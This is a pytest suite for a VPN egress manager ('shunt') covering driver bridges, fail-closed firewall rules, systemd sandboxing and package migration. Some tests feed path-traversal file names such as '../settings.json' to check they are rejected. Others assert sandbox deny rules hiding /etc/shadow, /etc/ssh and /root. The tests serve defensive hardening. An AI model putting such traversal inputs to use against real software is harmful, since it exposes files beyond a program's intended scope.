            return {"Answer": [{"type": 1, "data": "198.51.100.5"}]}
        assert ec.resolve4_doh("vpn.example", fetch=fetch) == "198.51.100.5"
        assert "1.1.1.1" in seen[0] and "8.8.8.8" in seen[1]

    def test_nothing_found_is_a_value_error(self):
        import egress_config as ec
        with pytest.raises(ValueError, match="cannot resolve vpn.example over DoH"):
            ec.resolve4_doh("vpn.example", tries=2, pause=0, fetch=lambda u: {"Status": 3})


class TestContractRefinements:
    def test_when(self):
        assert any("adapter.when" in x for x in er.validate(dict(OPENVPN, adapter={"when": "later"})))

    def test_file_is_a_plain_name(self):
        m = copy.deepcopy(OPENVPN)
        m["inputs"][0]["file"] = "../settings.json"
        assert any("a plain file name" in x for x in er.validate(m))

    def test_via(self):
        m = copy.deepcopy(WARP)
        m["port"]["via"] = {"socks": "relay:40001"}
        assert any("port.via.socks" in x for x in er.validate(m))


class TestLegacyUpstream:
    def make(self, env, upstream=None, params=None):
        e = er.Egress(shipped("trusttunnel"), er.slot("trusttunnel"), FakeSystem())
        d = env / "config" / "egress" / "trusttunnel"
        d.mkdir(parents=True)
        (d / "endpoint.toml").write_text("x")
        if upstream is not None:
            (d / "upstream").write_text(upstream)
        (env / "config" / "settings.json").write_text(
            json.dumps({"egresses": {"trusttunnel": {"params": params or {}}}}))
        return er.inputs_of(e)[0]["protocol"]

    def test_the_old_file_is_honoured(self, env):
        assert self.make(env, "http2\n") == "http2"

    def test_settings_win_over_it(self, env):
        assert self.make(env, "http2", {"protocol": "http3"}) == "http3"

    def test_garbage_falls_back_to_the_default(self, env):
        assert self.make(env, "quic") == "http3"


class TestMigration:
    post = (ROOT / "packaging/templates/postinst").read_text()
    pre = (ROOT / "packaging/templates/prerm").read_text()

    def test_upgrades_leave_drivers_running_and_restart_them(self):
        assert "dpkg --compare-versions \"${2:-0}\" lt 2.34.0~beta1 && drivers_go=1" in self.pre
        assert "--state=active 'shunt-driver@*'" in self.post
        # beta1-beta4's own prerm stops them anyway: enabled ones come back.
        assert "multi-user.target.wants/shunt-driver@*.service" in self.post

    def test_driver_enablement_is_never_forced(self):
        assert "$DRIVERS" not in self.post

    def test_drivers_are_migrated_not_restarted_under_the_old_unit(self):
        assert 'MIGRATED="trusttunnel amnezia"' in self.post
        assert 'EGRESSES=""' in self.post

    def test_old_unit_goes_before_new_one_starts(self):
        i = self.post.index('systemctl disable --now "$old"')
        assert i < self.post.index('systemctl enable "$new"')
        assert self.post.index("START_DRIVERS=\"$START_DRIVERS $new\"") < \
            self.post.index('for u in $START_DRIVERS; do')

    def test_rollback_brings_the_old_unit_back(self):
        ch = (ROOT / "tools/channel.sh").read_text()
        assert 'systemctl enable --now "$u"' in ch
        assert "fptn) u=shunt-fptn-egress.service" in ch and 'u="shunt-egress@$id.service"' in ch


# ── step 3: AmneziaWG and WARP as drivers ───────────────────────────────────

class TestAmneziaDriver:
    def bridge(self, env):
        drivers = [shipped(x) for x in ("amnezia", "warp", "trusttunnel", "warptt", "selftest")]
        e = er.Egress(drivers[0], er.slot("amnezia"), FakeSystem())
        return er.bridge_config(e, {"DNS": "10.99.0.2"}, drivers)

    def test_its_bridge_is_the_one_egress_netns_writes(self, env):
        ren = {"warp-via": "relay-awg", "warp-fallback": "relay-tt"}

        def norm(d):
            out = {}
            for k, v in d.items():
                if k in ("tag", "outboundTag", "fallbackTag"):
                    v = ren.get(v, v)
                elif k in ("inboundTag", "selector", "subjectSelector"):
                    v = [ren.get(x, x) for x in v]
                out[k] = v
            return out
        ours = json.loads(json.dumps(self.bridge(env)), object_hook=norm)
        assert ours == legacy_bridge("run_amnezia", "192.168.244.6", "1083")

    def test_warp_falls_back_through_trusttunnels_port(self, env):
        cfg = self.bridge(env)
        fb = [o for o in cfg["outbounds"] if o["tag"] == "warp-fallback"][0]
        assert fb["settings"]["servers"] == [{"address": "192.168.244.10", "port": 1086}]
        assert cfg["routing"]["balancers"] == [{"tag": "warp", "selector": ["warp-via"],
                                                "fallbackTag": "warp-fallback"}]

    def test_fail_closed_lets_exactly_the_fallback_through(self, env):
        drivers = [shipped(x) for x in ("amnezia", "warp", "trusttunnel", "warptt")]
        e = er.Egress(drivers[0], er.slot("amnezia"), FakeSystem())
        rules = output_rules(er.plumbing(e, "enp1s0", er.peers_of(e, drivers)))
        pkt = lambda dst, port: {"dev": "vd1n", "dst": dst, "state": "NEW", "proto": "tcp",
                                 "dport": port, "uid": 65534, "dir": "ORIGINAL"}
        assert _verdict(rules, pkt("192.168.244.10", 1086)) == "ACCEPT"
        assert _verdict(rules, pkt("192.168.244.10", 1084)) == "REJECT"
        assert _verdict(rules, pkt("192.168.244.5", 22)) == "REJECT"

    def test_same_commands_as_egress_netns_with_the_shipped_drivers(self, env, tmp_path):
        drivers = [shipped(x) for x in ("amnezia", "warp", "trusttunnel", "warptt")]
        e = er.Egress(drivers[0], er.slot("amnezia"), FakeSystem())
        ours = er.plumbing(e, "enp1s0", er.peers_of(e, drivers))
        ours = [tuple({"vd1": "veg-am", "vd1n": "veg-am-ns"}.get(a, a) for a in c) for c in ours]
        assert ours == legacy_setup(tmp_path, "amnezia")

    def test_client_unit_gets_env_runtime_dir_caps_and_tun(self, env):
        e = er.Egress(shipped("amnezia"), er.slot("amnezia"), FakeSystem())
        d = er.dropins(e, [("conf", Path("/opt/shunt/config/egress/amnezia/awg.conf"))])
        client, adapter = d["shunt-driver-client@amnezia.service"], d["shunt-driver-adapter@amnezia.service"]
        assert 'Environment="WG_PROCESS_FOREGROUND=1"' in client
        assert "RuntimeDirectory=amneziawg" in client and "RuntimeDirectory=amneziawg" in adapter
        assert "AmbientCapabilities=CAP_NET_ADMIN" in client and "DeviceAllow=/dev/net/tun rw" in client
        assert "LoadCredential=conf:/opt/shunt/config/egress/amnezia/awg.conf" in adapter
        assert "NetworkNamespacePath=/run/netns/amnezia" in adapter

    def test_adapter_after_ready_then_routes_then_bridge(self, env):
        m = shipped("amnezia")
        e = er.Egress(m, er.slot("amnezia"), FakeSystem(listening=["192.168.244.6:1083"]))
        (env / "run" / "amnezia").mkdir()
        (env / "run" / "amnezia" / "facts").write_text(
            "ADDRESS=10.8.0.10/32\nMTU=1380\nDNS=10.99.0.2\nENDPOINTS=203.0.113.52\n")
        assert er.supervise(e, [m], forever=False) == 0
        calls = e.sys.calls
        i_client = calls.index(("systemctl", "start", "--no-block", "shunt-driver-client@amnezia.service"))
        i_adapter = calls.index(("systemctl", "start", "shunt-driver-adapter@amnezia.service"))
        i_route = calls.index(("ip", "-n", "amnezia", "route", "replace", "default", "dev", "awg0"))
        i_bridge = calls.index(("systemctl", "start", "--no-block", "shunt-driver-bridge@amnezia.service"))
        assert i_client < i_adapter < i_route < i_bridge
        assert ("ip", "-n", "amnezia", "route", "add", "203.0.113.52/32", "via", "192.168.244.5") in calls

    def test_stale_root_runtime_dir_is_cleared_at_setup(self, env, monkeypatch):
        monkeypatch.setattr(er, "RUNTIME", env / "rt")
        (env / "rt" / "amneziawg").mkdir(parents=True)
        d = env / "config" / "egress" / "amnezia"
        d.mkdir(parents=True)
        (d / "awg.conf").write_text("x")
        e = er.Egress(shipped("amnezia"), er.slot("amnezia"), FakeSystem())
        er.setup(e, [])
        assert ("rm", "-rf", str(env / "rt" / "amneziawg")) in e.sys.calls

    def test_inputs_pass_mtu_and_i1_through(self, env):
        e = er.Egress(shipped("amnezia"), er.slot("amnezia"), FakeSystem())
        d = env / "config" / "egress" / "amnezia"
        d.mkdir(parents=True)
        (d / "awg.conf").write_text("x")
        i1 = {"enabled": True, "value": "<b 0x01><r 8>"}
        (env / "config" / "settings.json").write_text(
            json.dumps({"egresses": {"amnezia": {"params": {"mtu": 1360, "i1": i1}}}}))
        plain, files = er.inputs_of(e)
        assert plain == {"mtu": 1360, "i1": i1} and files == [("conf", d / "awg.conf")]

    def test_rest_of_shunt_points_at_the_driver(self):
        sys.path.insert(0, str(ROOT / "src" / "web"))
        sys.path.insert(0, str(ROOT / "src" / "scripts"))
        import egresses
        import health_monitor
        assert egresses.CATALOG["amnezia"]["unit"] == "shunt-driver@amnezia.service"
        assert (egresses.CATALOG["amnezia"]["host"], egresses.CATALOG["amnezia"]["port"]) == \
            ("192.168.244.6", 1083)
        assert (egresses.CATALOG["warp"]["host"], egresses.CATALOG["warp"]["port"]) == ("192.168.244.6", 1086)
        assert health_monitor.AWG_UNIT == "shunt-driver@amnezia"
        assert health_monitor.AWG[:4] == ["ip", "netns", "exec", "amnezia"]
        assert egresses.CATALOG["amnezia"]["iface"] == egresses.CATALOG["warp"]["iface"] == "vd1"
        assert 'MIGRATED="trusttunnel amnezia"' in (ROOT / "packaging/templates/postinst").read_text()


class TestAmneziaAdapter:
    def run(self, tmp_path, awg_rc=0):
        from test_egress_config import AWG
        bin_ = tmp_path / "bin"
        bin_.mkdir()
        log = tmp_path / "awg.log"
        (bin_ / "awg").write_text('#!/bin/sh\necho "$@" > "%s"\ncp "$3" "%s.conf"\nexit %d\n'
                                  % (log, log, awg_rc))
        (bin_ / "awg").chmod(0o755)
        (tmp_path / "cred").mkdir()
        (tmp_path / "cred" / "conf").write_text(AWG)
        run = tmp_path / "run"
        run.mkdir()
        adapter = tmp_path / "adapter"
        adapter.write_text((SHIPPED / "amnezia" / "adapter").read_text().replace(
            '"/opt/shunt/scripts"', repr(str(ROOT / "src" / "scripts"))))
        p = subprocess.run([sys.executable, "-I", str(adapter), str(bin_), str(tmp_path / "cred"), str(run)],
                           input=json.dumps({"mtu": 1360}), capture_output=True, text=True, timeout=30)
        return p, run, log

    def test_setconf_then_the_key_is_gone(self, tmp_path):
        p, run, log = self.run(tmp_path)
        assert p.returncode == 0, p.stderr
        assert log.read_text().split()[:2] == ["setconf", "awg0"]
        handed = (tmp_path / "awg.log.conf").read_text()
        assert "PrivateKey" in handed and "Address" not in handed and "MTU" not in handed
        assert not (run / "setconf.conf").exists()
        facts = er.parse_facts(p.stdout)
        assert facts == {"ADDRESS": "10.8.0.10/32", "MTU": "1360", "DNS": "10.99.0.2",
                         "ENDPOINTS": "203.0.113.52"}

    def test_setconf_failure_is_one_line_and_the_key_still_goes(self, tmp_path):
        p, run, _ = self.run(tmp_path, awg_rc=1)
        assert p.returncode == 1 and "awg setconf" in p.stderr and "Traceback" not in p.stderr
        assert not (run / "setconf.conf").exists()


class TestContractStep3:
    def test_fallback_needs_via(self):
        m = copy.deepcopy(WARP)
        m["port"]["fallback"] = {"driver": "trusttunnel", "port": 1086}
        assert any("only a port with a via" in x for x in er.validate(m))

    def test_env_names(self):
        m = copy.deepcopy(TT)
        m["client"]["env"] = {"bad name": "x"}
        assert any("client.env" in x for x in er.validate(m))

    def test_runtime_dirs_are_plain_names(self):
        assert any("runtime_dirs" in x for x in er.validate(dict(TT, runtime_dirs=["../etc"])))


# ── step 4: FPTN as a driver ────────────────────────────────────────────────

def legacy_fptn_bridge():
    script = (LEGACY / "fptn-egress.sh").read_text()
    doc = script[script.index('cat > "$CONF" <<EOF\n') + 20:script.index("\nEOF\n")]
    return json.loads(doc.replace("$NSIP", "192.168.244.2").replace("$SOCKS_PORT", "1082"))


class TestFptnDriver:
    def egress(self, **kw):
        return er.Egress(shipped("fptn"), er.slot("fptn"), FakeSystem(**kw))

    def test_keeps_its_address_and_port(self, env):
        e = self.egress()
        assert (e.slot.ns, e.slot.port, e.slot.host, e.slot.subnet) == \
            ("192.168.244.2", 1082, "192.168.244.1", "192.168.244.0/30")
        assert e.veth == "vd0"

    def test_its_bridge_is_the_one_fptn_egress_wrote(self, env):
        assert er.bridge_config(self.egress(), {}, [shipped("fptn")]) == legacy_fptn_bridge()

    def test_fail_closed_as_before(self, env):
        e = self.egress()
        rules = output_rules(er.plumbing(e, "enp1s0", er.peers_of(e, [shipped("fptn")])))
        pkt = lambda dst, **kw: dict({"dev": "vd0n", "dst": dst, "state": "NEW", "proto": "tcp",
                                      "dport": 443, "uid": 65534, "dir": "ORIGINAL"}, **kw)
        for dst in ("192.168.244.1", "192.168.244.5", "1.1.1.1", "172.20.0.1"):
            assert _verdict(rules, pkt(dst)) == "REJECT", dst
            assert _verdict(rules, pkt(dst, state="ESTABLISHED")) == "REJECT", dst
        assert _verdict(rules, pkt("192.168.244.1", state="ESTABLISHED", dir="REPLY")) == "ACCEPT"
        # The client (root) reaches its server over the veth.
        assert _verdict(rules, pkt("203.0.113.52", uid=0)) == "ACCEPT"

    def test_client_is_root_with_net_admin_only_and_secrets_hidden(self, env):
        d = er.dropins(self.egress(), [("token", Path("/opt/shunt/config/egress/fptn/token"))])
        client = d["shunt-driver-client@fptn.service"].splitlines()
        assert "User=root" in client and "DynamicUser=no" in client
        assert "CapabilityBoundingSet=CAP_NET_ADMIN" in client
        for p in ("/run/private", "/etc/shadow", "/etc/ssh", "/etc/fptn-client", "/root"):
            assert "InaccessiblePaths=-%s" % p in client, p
        assert "LogsDirectory=fptn" in client
        assert "LoadCredential=token:/opt/shunt/config/egress/fptn/token" in client
        assert not any(l.startswith("User=shunt-") for l in client)

    def test_other_drivers_stay_dynamic_users(self, env):
        e = er.Egress(shipped("amnezia"), er.slot("amnezia"), FakeSystem())
        client = er.dropins(e, [])["shunt-driver-client@amnezia.service"]
        assert "User=shunt-amnezia" in client and "User=root" not in client
        assert "InaccessiblePaths" not in client

    def test_template_keeps_its_sandbox_under_the_root_drop_in(self):
        u = unit("shunt-driver-client@.service")
        for k in ("ProtectSystem", "NoNewPrivileges", "InaccessiblePaths", "PrivateTmp"):
            assert k in u, k

    def test_missing_client_stops_setup_before_any_veth(self, env):
        d = env / "config" / "egress" / "fptn"
        d.mkdir(parents=True)
        (d / "token").write_text("fptn:x")
        e = self.egress()
        e.sys.missing = ("/usr/bin/fptn-client-cli",)
        with pytest.raises(RuntimeError, match="fptn-client-cli is not installed"):
            er.setup(e, [])
        assert not any(c[:3] == ("ip", "link", "add") for c in e.sys.calls)

    def test_inputs_from_the_files_the_servers_page_writes(self, env):
        d = env / "config" / "egress" / "fptn"
        d.mkdir(parents=True)
        (env / "fptn-token").write_text("fptn:abc")
        (env / "config" / "fptn-server").write_text("Czechia-Premium\n")
        (d / "token").symlink_to(env / "fptn-token")
        (d / "server").symlink_to("../../fptn-server")
        plain, files = er.inputs_of(self.egress())
        assert plain == {"server": "Czechia-Premium", "bypass": "obfuscation"}
        assert files == [("token", d / "token")]

    def test_rest_of_shunt_points_at_the_driver(self):
        sys.path.insert(0, str(ROOT / "src" / "web"))
        import egresses
        assert egresses.CATALOG["fptn"]["unit"] == "shunt-driver@fptn.service"
        main = (ROOT / "src/web/main.py").read_text()
        assert 'FPTN_UNIT = "shunt-driver@fptn"' in main and egresses.CATALOG["fptn"]["iface"] == "vd0"
        for gone in ("src/scripts/fptn-egress.sh", "src/scripts/egress-netns.sh", "src/doh_proxy_ns.py",
                     "systemd/shunt-fptn-egress.service", "systemd/shunt-egress@.service"):
            assert not (ROOT / gone).exists(), gone


class TestFptnClientWrapper:
    def run(self, tmp_path, inputs):
        bin_ = tmp_path / "bin"
        bin_.mkdir()
        (bin_ / "ip").write_text("#!/bin/sh\necho 'default via 192.168.244.1 dev vd0n'\n")
        (bin_ / "ip").chmod(0o755)
        fake = tmp_path / "fptn-client-cli"
        fake.write_text('#!/bin/sh\nfor a in "$@"; do echo "$a"; done\n')
        fake.chmod(0o755)
        cred = tmp_path / "cred"
        cred.mkdir()
        (cred / "token").write_text("fptn:secret\n")
        (cred / "inputs").write_text(json.dumps(inputs))
        w = tmp_path / "client"
        w.write_text((SHIPPED / "fptn" / "client").read_text().replace("/usr/bin/fptn-client-cli", str(fake)))
        p = subprocess.run(["sh", str(w), str(cred)], capture_output=True, text=True, timeout=30,
                           env={"PATH": "%s:/usr/bin:/bin" % bin_})
        assert p.returncode == 0, p.stderr
        a = p.stdout.splitlines()
        return {a[i]: a[i + 1] for i in range(0, len(a) - 1) if a[i].startswith("--")}

    def test_hands_over_token_route_server_and_bypass(self, tmp_path):
        args = self.run(tmp_path, {"server": "USA-2", "bypass": "sni-spoofing-chrome-149"})
        assert args["--access-token"] == "fptn:secret"
        assert (args["--out-network-interface"], args["--gateway-ip"]) == ("vd0n", "192.168.244.1")
        assert (args["--preferred-server"], args["--bypass-method"]) == ("USA-2", "sni-spoofing-chrome-149")
        assert (args["--tun-interface-name"], args["--tun-interface-ip"]) == ("fptn0", "10.77.0.1")
        assert args["--enable-ad-block"] == "false"

    def test_obfuscation_when_unset(self, tmp_path):
        assert self.run(tmp_path, {"server": "USA-2"})["--bypass-method"] == "obfuscation"

    def test_shipped_executable(self):
        import stat
        assert (SHIPPED / "fptn" / "client").stat().st_mode & stat.S_IXUSR
        assert "client) install -m 755" in (ROOT / "packaging/build.sh").read_text() or \
            "adapter|client) install -m 755" in (ROOT / "packaging/build.sh").read_text()


class TestContractStep4:
    def test_root_is_a_bool(self):
        m = copy.deepcopy(TT)
        m["client"]["root"] = "yes"
        assert any("client.root" in x for x in er.validate(m))

    def test_log_dirs_are_plain_names(self):
        assert any("log_dirs" in x for x in er.validate(dict(TT, log_dirs=["../var"])))
        assert not er.validate(dict(TT, log_dirs=["tt"]))


class TestFptnMigration:
    post = (ROOT / "packaging/templates/postinst").read_text()

    def test_old_unit_is_retired_and_out_of_the_units(self):
        assert re.search(r'^RETIRED="[^"]*shunt-fptn-egress\.service', self.post, re.M)
        units = self.post[self.post.index('UNITS="'):self.post.index('"', self.post.index('UNITS="') + 7)]
        assert "shunt-fptn-egress" not in units      # fptn-resolv-heal stays

    def test_enablement_follows_the_setting(self):
        i = self.post.index('if [ "$fptn_on" = 1 ]; then')
        block = self.post[i:i + 200]
        assert "systemctl enable shunt-driver@fptn.service" in block
        assert "systemctl disable shunt-driver@fptn.service" in block

    def test_running_old_unit_hands_over(self):
        i = self.post.index("systemctl is-active --quiet shunt-fptn-egress.service")
        block = self.post[i:i + 300]
        assert "systemctl stop shunt-fptn-egress.service" in block
        assert 'START_DRIVERS="$START_DRIVERS shunt-driver@fptn.service"' in block
        assert i < self.post.index("for u in $START_DRIVERS; do")

    def test_leftovers_are_cleared_only_where_the_old_script_ran(self):
        # The driver's namespace is called fptn too; only veth-fptn is the old one's.
        i = self.post.index("if ip link show veth-fptn")
        block = self.post[i:self.post.index("\n    fi\n", i)]
        assert "ip netns del fptn" in block and "pkill" not in block
        assert "ip netns del fptn" not in self.post[:i]

    def test_inputs_are_linked_to_where_the_page_writes(self):
        assert 'ln -sfn /etc/fptn-client/token "$BASE/config/egress/fptn/token"' in self.post
        assert 'ln -sfn ../../fptn-server "$BASE/config/egress/fptn/server"' in self.post

    def test_inputs_are_linked_only_after_a_migration_moved_the_config(self):
        # mv $OLD/config $BASE/config into an existing $BASE/config would
        # land in $BASE/config/config (Codex, PR #20).
        assert self.post.index('mv "$OLD/config"') < self.post.index('install -d -m 700 "$BASE/config/egress/fptn"')


def test_clone_stops_fptn_by_both_names():
    clone = (ROOT / "packaging/shunt-clone.sh").read_text()
    i = clone.index("for u in shunt-agwatch.timer")
    block = clone[i:clone.index("done'", i)]
    assert "shunt-driver@fptn.service" in block and "shunt-fptn-egress.service" in block
    assert 'systemctl disable --now "$u"' in block and 'systemctl mask "$u"' in block
